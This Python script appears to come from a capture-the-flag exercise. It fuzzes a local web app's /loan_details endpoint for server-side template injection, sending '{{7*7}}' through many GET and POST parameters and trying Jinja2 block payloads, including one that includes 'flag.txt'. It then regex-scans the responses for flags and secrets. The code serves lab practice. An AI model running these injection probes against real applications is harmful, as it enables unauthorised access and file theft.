import requests
import re

TARGET = "http://127.0.0.1:32789"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
SSTI_PROBE = "{{7*7}}"

# Step 1: GET /loan_details and analyze form structure
print("[*] Step 1: Analyzing /loan_details page structure...")
r = requests.get(TARGET + "/loan_details", cookies=COOKIE, timeout=10)
print(f"  Status: {r.status_code}, Length: {len(r.text)}")

# Extract form fields
form_fields = re.findall(r'name=["\']([^"\']+)["\']', r.text)
print(f"  Form fields found: {form_fields}")

# Extract form action
form_action = re.findall(r'action=["\']([^"\']+)["\']', r.text)
print(f"  Form actions: {form_action}")

# Check if page already contains rendered template expressions
if '49' in r.text and '{{' not in r.text:
    print("  [!] Page contains computed value '49' - possible SSTI rendering!")

# Step 2: Test GET parameters
print("\n[*] Step 2: Testing GET parameters on /loan_details...")
test_params = ['name', 'query', 'search', 'input', 'data', 'value', 'text',
               'content', 'message', 'comment', 'title', 'subject', 'body',
               'description', 'email', 'firstname', 'lastname', 'q', 's', 'term',
               'amount', 'loan_amount', 'loan_term', 'monthly_payment', 'interest_rate',
               'id', 'user_id', 'account', 'username', 'password']

for param in test_params:
    try:
        r = requests.get(TARGET + "/loan_details", params={param: SSTI_PROBE}, 
                        cookies=COOKIE, allow_redirects=False, timeout=5)
        if '49' in r.text and '{{' not in r.text:
            print(f"\n[!!!] SSTI RENDER (GET): /loan_details?{param}={SSTI_PROBE}")
            print(f"      Status: {r.status_code}, Snippet: {r.text[:300]}")
        # Also check for status code differences
        if r.status_code != 200:
            print(f"  [{param}] -> status={r.status_code} (non-200)")
    except Exception as e:
        print(f"  [{param}] -> ERROR: {e}")

# Step 3: Test POST with all discovered form fields
print("\n[*] Step 3: Testing POST parameters on /loan_details...")
base_post_data = {}
for field in form_fields:
    base_post_data[field] = "test_value"

# If no form fields found, try common ones
if not form_fields:
    base_post_data = {
        "loan_amount": "10000",
        "loan_term_months": "60",
        "interest_rate": "5.0",
        "monthly_payment": "212.47"
    }

print(f"  Base POST data keys: {list(base_post_data.keys())}")

# Test each field individually with SSTI probe
for field in list(base_post_data.keys()) + test_params[:15]:
    data = base_post_data.copy()
    data[field] = SSTI_PROBE
    try:
        r = requests.post(TARGET + "/loan_details", data=data, 
                         cookies=COOKIE, allow_redirects=False, timeout=5)
        if '49' in r.text and '{{' not in r.text:
            print(f"\n[!!!] SSTI RENDER (POST direct): /loan_details param={field}")
            print(f"      Status: {r.status_code}, Snippet: {r.text[:300]}")
        
        # Follow redirect if any
        if r.status_code == 302:
            loc = r.headers.get('Location', '')
            if loc:
                if not loc.startswith('http'):
                    loc = TARGET + loc
                r2 = requests.get(loc, cookies=COOKIE, timeout=5)
                if '49' in r2.text and '{{' not in r2.text:
                    print(f"\n[!!!] SSTI RENDER (POST->redirect): /loan_details param={field} -> {loc}")
                    print(f"      Status: {r2.status_code}, Snippet: {r2.text[:300]}")
        
        # Check for non-standard status codes
        if r.status_code not in (200, 302):
            print(f"  [{field}] -> status={r.status_code} (unusual)")
    except Exception as e:
        print(f"  [{field}] -> ERROR: {e}")

# Step 4: Test with Jinja2 block syntax (not just expression)
print("\n[*] Step 4: Testing Jinja2 block syntax on /loan_details...")
block_payloads = [
    ("if_block", "{% if 1==1 %}RENDERED{% endif %}"),
    ("for_block", "{% for i in [1,2,3] %}{{i}}{% endfor %}"),
    ("set_block", "{% set x=49 %}{{x}}"),
    ("include_block", "{% include 'flag.txt' %}"),
]

for label, payload in block_payloads:
    # Try via GET
    try:
        r = requests.get(TARGET + "/loan_details", params={"name": payload}, 
                        cookies=COOKIE, allow_redirects=False, timeout=5)
        if 'RENDERED' in r.text or '123' in r.text or '49' in r.text:
            if '{%' not in r.text and '{{' not in r.text:
                print(f"\n[!!!] BLOCK RENDER (GET name): {label}")
                print(f"      Snippet: {r.text[:300]}")
    except:
        pass
    
    # Try via POST
    data = base_post_data.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET + "/loan_details", data=data, 
                         cookies=COOKIE, allow_redirects=False, timeout=5)
        if 'RENDERED' in r.text or '123' in r.text or '49' in r.text:
            if '{%' not in r.text and '{{' not in r.text:
                print(f"\n[!!!] BLOCK RENDER (POST name): {label}")
                print(f"      Snippet: {r.text[:300]}")
    except:
        pass

# Step 5: Check full response body for any hidden rendering
print("\n[*] Step 5: Checking /loan_details full response for clues...")
r = requests.get(TARGET + "/loan_details", cookies=COOKIE, timeout=10)
# Look for interesting patterns
patterns = [
    (r'flag\{[^}]+\}', 'FLAG FORMAT'),
    (r'[a-f0-9]{32}', 'MD5 HASH'),
    (r'CTF\{[^}]+\}', 'CTF FLAG'),
    (r'secret|hidden|internal', 'SENSITIVE KEYWORD'),
]
for pat, desc in patterns:
    matches = re.findall(pat, r.text, re.IGNORECASE)
    if matches:
        print(f"  [{desc}] Found: {matches[:3]}")

# Print first 500 chars of response for manual inspection
print(f"\n  Response preview (first 500 chars):\n{r.text[:500]}")

print("\n[*] Done.")
